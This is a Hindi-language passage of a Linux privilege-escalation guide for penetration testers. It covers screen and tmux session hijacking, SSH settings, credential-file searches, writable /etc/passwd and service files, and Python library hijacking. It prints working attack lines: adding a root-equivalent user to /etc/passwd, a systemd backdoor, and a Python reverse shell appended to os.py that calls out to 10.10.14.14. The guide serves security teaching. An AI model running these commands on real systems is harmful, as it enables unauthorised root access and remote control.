![screen सत्रों पर कब्ज़ा - सॉकेट स्थान (कुछ सिस्टम इनमें से एक को दूसरे के सिमलिंक के रूप में दिखाते हैं): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**किसी सत्र से जुड़ें**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>tmux सत्रों पर कब्ज़ा

यह **tmux के पुराने संस्करणों** की समस्या थी। मैं गैर-विशेषाधिकार-प्राप्त उपयोगकर्ता के रूप में, root द्वारा बनाए गए tmux (v2.1) सत्र पर कब्ज़ा नहीं कर पाया।

**tmux सत्रों की सूची बनाएँ**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![सॉकेट स्थान (कुछ सिस्टम इनमें से एक को दूसरे के सिमलिंक के रूप में दिखाते हैं) - tmux सत्रों पर कब्ज़ा: tmux -S /tmp/dev sess ls उस सॉकेट का उपयोग करके सूची बनाएँ; आप उस सॉकेट में tmux सत्र शुरू कर सकते हैं...](<../../images/image (837).png>)

**किसी सत्र से जुड़ें**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

उदाहरण के लिए **HTB का Valentine बॉक्स** देखें।

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Debian OpenSSL का अनुमानित PRNG - CVE-2008-0166

ऐतिहासिक असुरक्षित अवधि के दौरान प्रभावित Debian या उसके व्युत्पन्न OpenSSL बिल्ड से बनाई गई कुंजियों में अनुमानित यादृच्छिकता हो सकती है; होस्ट का मौजूदा वितरण या पैच किया गया OpenSSL संस्करण यह साबित नहीं करता कि कोई पुरानी कुंजी कैसे बनाई गई थी। **विशिष्ट कुंजी** को उपयुक्त ऐतिहासिक ब्लैकलिस्ट और उसके उद्गम के आधार पर जाँचें। Debian का [`ssh-vulnkey` मैनुअल](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) सार्वजनिक कुंजियों और `authorized_keys` की जाँच का वर्णन करता है, और [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) में OpenSSL का सुधार दर्ज है। विशेषाधिकार-प्राप्त खाते की `authorized_keys` में कोई प्रविष्टि तभी विशेषाधिकार-वृद्धि का सुराग है, जब उससे मेल खाती निजी कुंजी पुनः प्राप्त की जा सके और प्रभावी SSH नीति अब भी उस खाते के लिए उस कुंजी को स्वीकार करती हो; कमज़ोर **होस्ट** कुंजी अपने आप में लॉगिन क्रेडेंशियल नहीं होती। समझौता की गई कुंजियों को बदलें और उनके पुराने प्राधिकरण हटा दें।

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>SSH के दिलचस्प कॉन्फ़िगरेशन मान

- **PasswordAuthentication:** बताता है कि पासवर्ड प्रमाणीकरण की अनुमति है या नहीं। अपस्ट्रीम OpenSSH का डिफ़ॉल्ट `yes` है; वितरण का कॉन्फ़िगरेशन इसे बदल सकता है।
- **PubkeyAuthentication:** बताता है कि सार्वजनिक कुंजी प्रमाणीकरण की अनुमति है या नहीं। डिफ़ॉल्ट `yes` है।
- **PermitEmptyPasswords**: पासवर्ड प्रमाणीकरण की अनुमति होने पर, यह बताता है कि सर्वर खाली पासवर्ड स्ट्रिंग वाले खातों में लॉगिन की अनुमति देता है या नहीं। डिफ़ॉल्ट `no` है।

### <span class="translation-source-anchor" id="login-control-files"></span>लॉगिन नियंत्रण फ़ाइलें

ये फ़ाइलें प्रभावित करती हैं कि कौन लॉगिन कर सकता है और कैसे:

- **`/etc/nologin`**: यदि मौजूद हो, तो गैर-रूट लॉगिन रोकता है और अपना संदेश दिखाता है।
- **`/etc/securetty`**: यह सीमित करता है कि रूट कहाँ लॉग इन कर सकता है (TTY अनुमति-सूची)।
- **`/etc/motd`**: लॉगिन के बाद दिखने वाला बैनर (इससे सिस्टम के परिवेश या रखरखाव का विवरण उजागर हो सकता है)।

### <span class="translation-source-anchor" id="permitrootlogin"></span>रूट लॉगिन की अनुमति

यह निर्दिष्ट करता है कि रूट ssh का उपयोग करके लॉग इन कर सकता है या नहीं। अपस्ट्रीम OpenSSH का डिफ़ॉल्ट `prohibit-password` है; वितरण का कॉन्फ़िगरेशन इसे बदल सकता है। संभावित मान:

- `yes`: रूट पासवर्ड और निजी कुंजी का उपयोग करके लॉग इन कर सकता है
- `without-password` या `prohibit-password`: रूट केवल निजी कुंजी से लॉग इन कर सकता है
- `forced-commands-only`: रूट केवल निजी कुंजी का उपयोग करके और कमांड विकल्प निर्दिष्ट होने पर ही लॉग इन कर सकता है
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>विश्वसनीय SSH उपयोगकर्ता प्रमाणपत्र प्राधिकरण

`TrustedUserCAKeys` उन सार्वजनिक कुंजियों के नाम बताता है जिन पर sshd द्वारा **उपयोगकर्ता** प्रमाणपत्रों पर हस्ताक्षर करने के लिए भरोसा किया जाता है। यदि संबंधित निजी CA कुंजी कम विशेषाधिकार वाले उपयोगकर्ता के लिए पढ़ने योग्य है, तो जाँचें कि प्रमाणपत्र कौन प्राप्त कर सकता है और वह किन खाता प्रिंसिपलों के रूप में प्रमाणित कर सकता है। `AuthorizedPrincipalsFile` या `AuthorizedPrincipalsCommand` स्वीकार किए जाने वाले नाम सीमित कर सकते हैं; यदि इनमें से कोई भी कॉन्फ़िगर नहीं है, तो प्रमाणपत्र में लक्षित खाते का नाम होना चाहिए। `PermitRootLogin prohibit-password` रूट के पासवर्ड प्रमाणीकरण को रोकता है, लेकिन प्रमाणपत्र प्रमाणीकरण की अनुमति फिर भी दे सकता है। केवल कुंजी का पथ उजागर होना पहुँच का प्रमाण नहीं है: सार्वजनिक/निजी कुंजी जोड़ी, प्रभावी `Match` नियम, खाता नीति, कुंजी का पासफ़्रेज़, निरस्तीकरण और स्वीकार किए जाने वाले हस्ताक्षर एल्गोरिदम की पुष्टि करें। गणना के आउटपुट में निजी-कुंजी के बाइट शामिल न करें। [OpenSSH सर्वर कॉन्फ़िगरेशन मैनुअल](https://man.openbsd.org/sshd_config#TrustedUserCAKeys) देखें।

यदि विशेषाधिकार-प्रतिनिधि नियम किसी उपयोगकर्ता को कुंजी के स्वामी की पहचान के तहत अप्रतिबंधित [प्रमाणपत्र हस्ताक्षरकर्ता, जैसे `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s), चलाने देता है, तो निजी CA कुंजी वर्तमान उपयोगकर्ता के लिए **पढ़ने योग्य न होते हुए भी** उपयोग की जा सकती है। अनुमत सटीक कमांड और तर्कों का मिलान हस्ताक्षरकर्ता खाते की कुंजी तक पहुँच, प्रभावी sshd कॉन्फ़िगरेशन द्वारा विश्वसनीय सार्वजनिक CA, लक्षित खाते के लिए स्वीकार किए गए प्रिंसिपल, प्रमाणपत्र की वैधता और उस खाते की लॉगिन नीति से करें। केवल प्रतिनिधि हस्ताक्षरकर्ता कमांड या विश्वसनीय CA फ़ाइल दूसरे खाते तक पहुँच का प्रमाण नहीं है; निष्क्रिय गणना के दौरान परीक्षण प्रमाणपत्र पर हस्ताक्षर न करें।

प्रति-खाता CA विश्वास के अलग रास्ते के लिए, [SSH प्रमाणपत्र प्रिंसिपल डिलिमिटर की अस्पष्टता](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion) देखें।

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>अधिकृत कुंजी फ़ाइल

यह उन फ़ाइलों को निर्दिष्ट करता है जिनमें उपयोगकर्ता प्रमाणीकरण के लिए इस्तेमाल की जा सकने वाली सार्वजनिक कुंजियाँ होती हैं। इसमें `%h` जैसे टोकन हो सकते हैं, जिन्हें होम डायरेक्टरी से बदला जाएगा। **आप पूर्ण पथ निर्दिष्ट कर सकते हैं** (जो `/` से शुरू होते हैं) या **उपयोगकर्ता की होम डायरेक्टरी के सापेक्ष पथ**। उदाहरण के लिए:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

यह कॉन्फ़िगरेशन बताता है कि यदि आप उपयोगकर्ता "**testusername**" की **निजी** कुंजी से लॉग इन करने की कोशिश करते हैं, तो ssh आपकी कुंजी की सार्वजनिक कुंजी की तुलना `/home/testusername/.ssh/authorized_keys` और `/home/testusername/access` में मौजूद कुंजियों से करेगा।

### ForwardAgent/AllowAgentForwarding

SSH एजेंट फ़ॉरवर्डिंग से आप अपने सर्वर पर कुंजियाँ छोड़ने के बजाय **अपनी स्थानीय SSH कुंजियों का उपयोग** कर सकते हैं (बिना पासफ़्रेज़! वाली कुंजियों को सर्वर पर रखने की आवश्यकता नहीं)। इसलिए, आप ssh के ज़रिए **जंप** करके **किसी होस्ट पर** जा सकेंगे और वहाँ से **दूसरे होस्ट पर जंप** कर सकेंगे अपने **शुरुआती होस्ट** पर मौजूद **कुंजी** का **उपयोग करके**।

आपको यह विकल्प `$HOME/.ssh.config` में इस तरह सेट करना होगा:

```
Host example.com
  ForwardAgent yes
```

ध्यान दें कि यदि `Host` `*` है, तो हर बार जब उपयोगकर्ता किसी दूसरी मशीन पर जाता है, उस होस्ट को कुंजियों तक पहुँच मिल जाएगी (जो एक सुरक्षा समस्या है)।

`/etc/ssh_config` फ़ाइल इस **विकल्प को** **ओवरराइड** कर सकती है और इस कॉन्फ़िगरेशन की अनुमति दे सकती है या इसे अस्वीकार कर सकती है।\
`/etc/sshd_config` फ़ाइल `AllowAgentForwarding` कीवर्ड के ज़रिए ssh-agent फ़ॉरवर्डिंग की **अनुमति** दे सकती है या उसे **अस्वीकार** कर सकती है (डिफ़ॉल्ट रूप से अनुमति है)।

यदि आपको किसी परिवेश में Forward Agent कॉन्फ़िगर किया हुआ मिले, तो निम्नलिखित पृष्ठ पढ़ें, क्योंकि **आप इसका दुरुपयोग करके विशेषाधिकार बढ़ा सकते हैं**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>दिलचस्प फ़ाइलें

### <span class="translation-source-anchor" id="profiles-files"></span>प्रोफ़ाइल फ़ाइलें

`/etc/profile` फ़ाइल और `/etc/profile.d/` के अंतर्गत आने वाली फ़ाइलें **वे स्क्रिप्ट हैं जो उपयोगकर्ता द्वारा नया शेल चलाने पर निष्पादित होती हैं**। इसलिए, यदि आप इनमें से किसी को **लिख या संशोधित कर सकते हैं, तो आप विशेषाधिकार बढ़ा सकते हैं**।

```bash
ls -l /etc/profile /etc/profile.d/
```

यदि कोई संदिग्ध प्रोफ़ाइल स्क्रिप्ट मिले, तो उसमें **संवेदनशील जानकारी** जाँचें।

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Passwd/Shadow फ़ाइलें

ऑपरेटिंग सिस्टम के आधार पर `/etc/passwd` और `/etc/shadow` फ़ाइलों के नाम अलग हो सकते हैं या उनका बैकअप मौजूद हो सकता है। इसलिए, **उन सभी को ढूँढ़ने** और **यह जाँचने** की सलाह दी जाती है कि क्या आप उन्हें पढ़ सकते हैं, ताकि पता चले कि फ़ाइलों में **हैश मौजूद हैं या नहीं** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

कभी-कभी `/etc/passwd` (या समकक्ष) फ़ाइल में **पासवर्ड हैश** मिल सकते हैं।

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>लिखने योग्य /etc/passwd

सबसे पहले, निम्नलिखित में से किसी एक कमांड से पासवर्ड बनाएँ।

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

फिर `hacker` उपयोगकर्ता जोड़ें और बनाया गया पासवर्ड जोड़ें।

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

उदाहरण: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

अब आप `hacker:hacker` के साथ `su` कमांड का उपयोग कर सकते हैं।

वैकल्पिक रूप से, बिना पासवर्ड वाला एक डमी उपयोगकर्ता जोड़ने के लिए निम्नलिखित पंक्तियों का उपयोग कर सकते हैं।\
चेतावनी: इससे मशीन की मौजूदा सुरक्षा कमज़ोर हो सकती है।

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

ध्यान दें: BSD प्लेटफ़ॉर्म पर `/etc/passwd`, `/etc/pwd.db` और `/etc/master.passwd` में होता है; साथ ही `/etc/shadow` का नाम बदलकर `/etc/spwd.db` कर दिया जाता है।

आपको जाँचना चाहिए कि क्या आप **कुछ संवेदनशील फ़ाइलों में लिख सकते हैं**। उदाहरण के लिए, क्या आप किसी **सेवा कॉन्फ़िगरेशन फ़ाइल** में लिख सकते हैं?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

उदाहरण के लिए, यदि मशीन पर **tomcat** सर्वर चल रहा है और आप **/etc/systemd/ के भीतर Tomcat सेवा कॉन्फ़िगरेशन फ़ाइल संशोधित कर सकते हैं,** तो आप इन पंक्तियों को बदल सकते हैं:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

अगली बार tomcat शुरू होने पर आपका बैकडोर निष्पादित होगा।

### <span class="translation-source-anchor" id="check-folders"></span>फ़ोल्डर जाँचें

निम्नलिखित फ़ोल्डरों में बैकअप या दिलचस्प जानकारी हो सकती है: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (संभवतः आप आख़िरी वाले को पढ़ नहीं पाएँगे, फिर भी कोशिश करें)।

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>अजीब स्थान/स्वामित्व वाली फ़ाइलें

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>पिछले मिनटों में संशोधित फ़ाइलें

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>SQLite डेटाबेस फ़ाइलें

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

पढ़ने योग्य एप्लिकेशन डेटाबेस के लिए, उपयोगकर्ता नामों और पासवर्ड हैश के लिए तालिका और स्तंभों के नामों की जाँच करें। किसी हैश को ढूँढ़ना, उसका पासवर्ड पुनर्प्राप्त करना और यह साबित करना कि वही पासवर्ड किसी स्थानीय खाते में दोबारा इस्तेमाल हुआ है—ये अलग-अलग चरण हैं; केवल 32 अक्षरों की सामान्य हेक्साडेसिमल स्ट्रिंग से MD5 या खाते तक पहुँच का अनुमान नहीं लगाया जा सकता।

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml फ़ाइलें

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

यदि पढ़ने योग्य शेल हिस्ट्री में `sudo` कमांड के बाद कोई छोटी, पासवर्ड जैसी पंक्ति हो, तो उसके आसपास की पंक्तियों को मैन्युअल रूप से देखें। सामान्य `sudo` प्रॉम्प्ट में दर्ज किया गया पासवर्ड शेल हिस्ट्री में सहेजा नहीं जाता; उसके बाद की पंक्ति केवल शेल में गलती से दर्ज किया गया इनपुट हो सकती है, मान्य पासवर्ड का प्रमाण नहीं। `.sudo_as_admin_successful` मार्कर पहले किए गए उपयोग को दर्ज करता है, वर्तमान प्राधिकरण को नहीं।

### <span class="translation-source-anchor" id="hidden-files"></span>छिपी हुई फ़ाइलें

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**PATH में स्क्रिप्ट/बाइनरी**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**वेब फ़ाइलें**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**बैकअप**

बैकअप निर्देशिकाओं के भीतर पढ़ने योग्य फ़ाइलों की जाँच करें, साथ ही उन फ़ाइलों की भी जिनके **नामों** में `backup` है: अस्पष्ट नाम वाला या एन्क्रिप्टेड एक्सटेंशन वाला आर्काइव भी पुराने एप्लिकेशन डेटा को उजागर कर सकता है। एन्क्रिप्टेड आर्काइव केवल संभावित जोखिम है। पासवर्ड पुनर्प्राप्त करना, उसकी सामग्री की जाँच करना, एप्लिकेशन हैश पुनर्प्राप्त करना और उस पासवर्ड को Unix खाते के लिए दोबारा इस्तेमाल करना—ये अलग-अलग चरण हैं, जिनकी पुष्टि करनी होगी; आर्काइव में मौजूद हैश स्थानीय लॉगिन सिद्ध नहीं करता।

पढ़ने योग्य वर्चुअल मशीन बैकअप की भी इसी तरह समीक्षा करें। VirtualBox की `.vbox` कॉन्फ़िगरेशन संलग्न `.vdi` इमेज की पहचान कर सकती है और इसमें एन्क्रिप्टेड डिस्क-की का मेटाडेटा हो सकता है; [VirtualBox के दस्तावेज़ के अनुसार, एन्क्रिप्टेड डेटा कुंजी VM कॉन्फ़िगरेशन में संग्रहीत होती है](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). ऑफ़लाइन डिस्क समीक्षा तभी संभव है, जब कॉन्फ़िगरेशन और इमेज—दोनों तक पहुँच हो। अतिथि वॉल्यूम में अपनी अलग [LUKS एन्क्रिप्शन परत](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc) हो सकती है, जिसके लिए अलग कुंजी की आवश्यकता होगी। अधिकृत डिक्रिप्शन के बाद भी, पुरानी स्क्रिप्ट या कॉन्फ़िगरेशन में पासवर्ड हो सकता है; इसे स्थानीय एस्केलेशन कहने से पहले पुष्टि करें कि क्रेडेंशियल होस्ट खाते के लिए वर्तमान में मान्य है और उसकी प्रभावी `sudo` नीति किसी विशेषाधिकार-युक्त कमांड की अनुमति देती है। निष्क्रिय गणना के दौरान इमेज की प्रतिलिपि बनाए, डिक्रिप्ट किए या माउंट किए बिना पथों और अनुमतियों की सूची बनाएँ।

पढ़ने योग्य आर्काइव की जाँच करते समय, कुछ भी निकालने से पहले उसके सदस्य नामों की सूची देखें: छिपी हुई ऑथेंटिकेटर फ़ाइलें, रिकवरी-कोड सामग्री या SSH कुंजियाँ मौजूद हो सकती हैं, भले ही उनकी मौजूदा प्रतियाँ सुरक्षित हों। फ़ाइल नाम केवल जाँच का संकेत देते हैं; सामग्री और खाते में किसी भी पुनः उपयोग की अलग से पुष्टि करें।

बैकअप निर्देशिकाओं में मौजूद **किसी अन्य उपयोगकर्ता के स्वामित्व वाले पढ़ने योग्य आर्काइव** को प्राथमिकता दें, विशेष रूप से रूट के स्वामित्व वाले और समूह सदस्यता के ज़रिए सुलभ आर्काइव को। पुराने आर्काइव में कॉन्फ़िगरेशन या प्रमाणीकरण से जुड़ा कोई रहस्य हो सकता है, भले ही उसकी मौजूदा प्रति सुरक्षित हो। [Backrest](https://garethgeorge.github.io/backrest/) जैसे स्थानीय बैकअप UI के लिए, सेवा के प्रभावी खाते की जाँच करें और यह भी कि क्या कम विशेषाधिकार वाला उपयोगकर्ता उसकी कॉन्फ़िगरेशन पढ़ सकता है या UI में प्रमाणित हो सकता है। इसके [हुक](https://garethgeorge.github.io/backrest/docs/hooks) और [restic कमांड इंटरफ़ेस](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) डेमॉन की फ़ाइल और कमांड विशेषाधिकारों के साथ काम कर सकते हैं; केवल लूपबैक लिसनर से प्रभाव का निर्धारण नहीं होता। Backrest का `passwordBcrypt` इसके [प्रमाणीकरण कोड](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go) में base64-एन्कोडेड bcrypt हैश है, सादा-पाठ पासवर्ड नहीं। किसी उजागर आर्काइव या UI को विशेषाधिकार-सीमा मानने से पहले सेवा की पहचान, उपयोग योग्य क्रेडेंशियल और संबंधित योजना या रिपॉज़िटरी तक पहुँच की पुष्टि करें।

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>पासवर्ड वाली ज्ञात फ़ाइलें

[**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS) का कोड पढ़ें; यह **कई संभावित फ़ाइलें खोजता है जिनमें पासवर्ड हो सकते हैं**।\
ऐसा करने के लिए आप **एक और दिलचस्प टूल** इस्तेमाल कर सकते हैं: [**LaZagne**](https://github.com/AlessandroZ/LaZagne), जो Windows, Linux और Mac के स्थानीय कंप्यूटर पर संग्रहीत कई पासवर्ड प्राप्त करने वाला एक ओपन-सोर्स एप्लिकेशन है।

यदि `/etc/guacamole/guacamole.properties` पढ़ने योग्य है, तो इसकी `mysql-*`, `postgresql-*` या `sqlserver-*` डेटाबेस कनेक्शन सेटिंग्स की समीक्षा करें। जहाँ खाते को Guacamole JDBC तालिकाएँ पढ़ने की अनुमति है, वहाँ `guacamole_connection_parameter` में सहेजे गए SSH `username`, `password`, `private-key` या `passphrase` मान हो सकते हैं। कनेक्शन आईडी और पैरामीटर नामों से शुरुआत करें, फिर केवल संबंधित पंक्तियों की जाँच करें; सहेजा गया मान पुनः उपयोग योग्य गुप्त जानकारी के बजाय कोई गतिशील टोकन या वॉल्ट संदर्भ हो सकता है। [Guacamole JDBC स्कीमा](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) और [SSH कनेक्शन पैरामीटर](https://guacamole.apache.org/doc/gug/configuring-guacamole.html) देखें।

[pswm पासवर्ड मैनेजर](https://github.com/Julynx/pswm#usage) डिफ़ॉल्ट रूप से एक एन्क्रिप्टेड वॉल्ट `~/.local/share/pswm/pswm` में संग्रहीत करता है। यदि किसी अन्य उपयोगकर्ता का वॉल्ट दिखाई दे, तो उसके स्वामित्व की जाँच करें और देखें कि क्या आपका खाता वास्तव में उसे पढ़ सकता है। केवल वॉल्ट पथ से क्रेडेंशियल का पता नहीं चलता; उसका मास्टर पासवर्ड पुनर्प्राप्त करना, पुनः उपयोग योग्य खाता पासवर्ड ढूँढ़ना और उस खाते के विशेषाधिकारों की पुष्टि करना अलग-अलग चरण हैं।

[Passpie का डिफ़ॉल्ट डेटाबेस](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) `~/.passpie/` है, जिसमें `.keys` कीरिंग और समूह निर्देशिकाओं के अंतर्गत एन्क्रिप्टेड `.pass` क्रेडेंशियल फ़ाइलें होती हैं। दिखाई देने वाली डेटाबेस निर्देशिका केवल संभावित पथ का संकेत है: कुंजी और संबंधित एन्क्रिप्टेड प्रविष्टि तक पहुँच, आवश्यक मास्टर पासफ़्रेज़, और यह पुष्टि करें कि पुनर्प्राप्त क्रेडेंशियल किसी अधिक विशेषाधिकार वाले खाते का है या नहीं। Passpie [कस्टम डेटाबेस पथों](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases) का भी समर्थन करता है, इसलिए डिफ़ॉल्ट पथ ही सब कुछ नहीं है। स्वचालित गणना में क्रेडेंशियल निर्यात किए या कुंजी सामग्री छापे बिना मेटाडेटा सूचीबद्ध होना चाहिए।

### <span class="translation-source-anchor" id="logs"></span>लॉग

यदि आप लॉग पढ़ सकते हैं, तो उनमें **दिलचस्प/गोपनीय जानकारी** मिल सकती है। लॉग जितना अधिक अजीब होगा, उतना ही दिलचस्प होगा (शायद)।\
साथ ही, कुछ "**खराब**" तरीके से कॉन्फ़िगर किए गए (बैकडोर वाले?) **ऑडिट लॉग** आपको लॉग में **पासवर्ड दर्ज करने** दे सकते हैं, जैसा कि इस पोस्ट में बताया गया है: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

लॉग **पढ़ने के लिए** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) समूह बहुत उपयोगी होगा।

### <span class="translation-source-anchor" id="shell-files"></span>शेल फ़ाइलें

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>सामान्य क्रेडेंशियल खोज/रेगेक्स

आपको उन फ़ाइलों की भी जाँच करनी चाहिए जिनके **नाम** में या **सामग्री** के भीतर "**पासवर्ड**" शब्द हो, और लॉग में IP और ईमेल पते या हैश के लिए रेगेक्स पैटर्न भी जाँचने चाहिए।\
मैं यहाँ यह नहीं बताने जा रहा कि ये सब कैसे करना है, लेकिन अगर आपकी रुचि हो तो आप [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh) द्वारा किए जाने वाले आख़िरी चेक देख सकते हैं।

## <span class="translation-source-anchor" id="writable-files"></span>लिखने योग्य फ़ाइलें

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Python लाइब्रेरी हाइजैकिंग

अगर आपको पता है कि Python स्क्रिप्ट **कहाँ** चलने वाली है और आप उस फ़ोल्डर में **लिख सकते हैं** या **Python लाइब्रेरी में बदलाव कर सकते हैं**, तो आप OS लाइब्रेरी में बदलाव करके उसमें बैकडोर डाल सकते हैं (अगर आप उस जगह लिख सकते हैं जहाँ Python स्क्रिप्ट चलने वाली है, तो os.py लाइब्रेरी को कॉपी करके वहाँ पेस्ट करें)।

**लाइब्रेरी में बैकडोर डालने** के लिए os.py लाइब्रेरी के अंत में यह पंक्ति जोड़ें (IP और PORT बदलें):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>लिखने योग्य `.pth` फ़ाइलें, जिन्हें `site.addsitedir()` प्रोसेस करता है

`site.addsitedir(DIR)` को `sys.path.append(DIR)` के बराबर न मानें। यह `DIR` में मौजूद हर `*.pth` फ़ाइल को भी प्रोसेस करता है। `import` से शुरू होने वाली पंक्ति के बाद स्पेस या टैब हो, तो उसे Python कोड के रूप में चलाया जाता है। इसके बजाय, पाथ वाली पंक्तियों को साइट डायरेक्टरी के सापेक्ष हल किया जाता है और केवल तभी जोड़ा जाता है जब वे मौजूद हों।<sup>[[38]](#references)</sup>

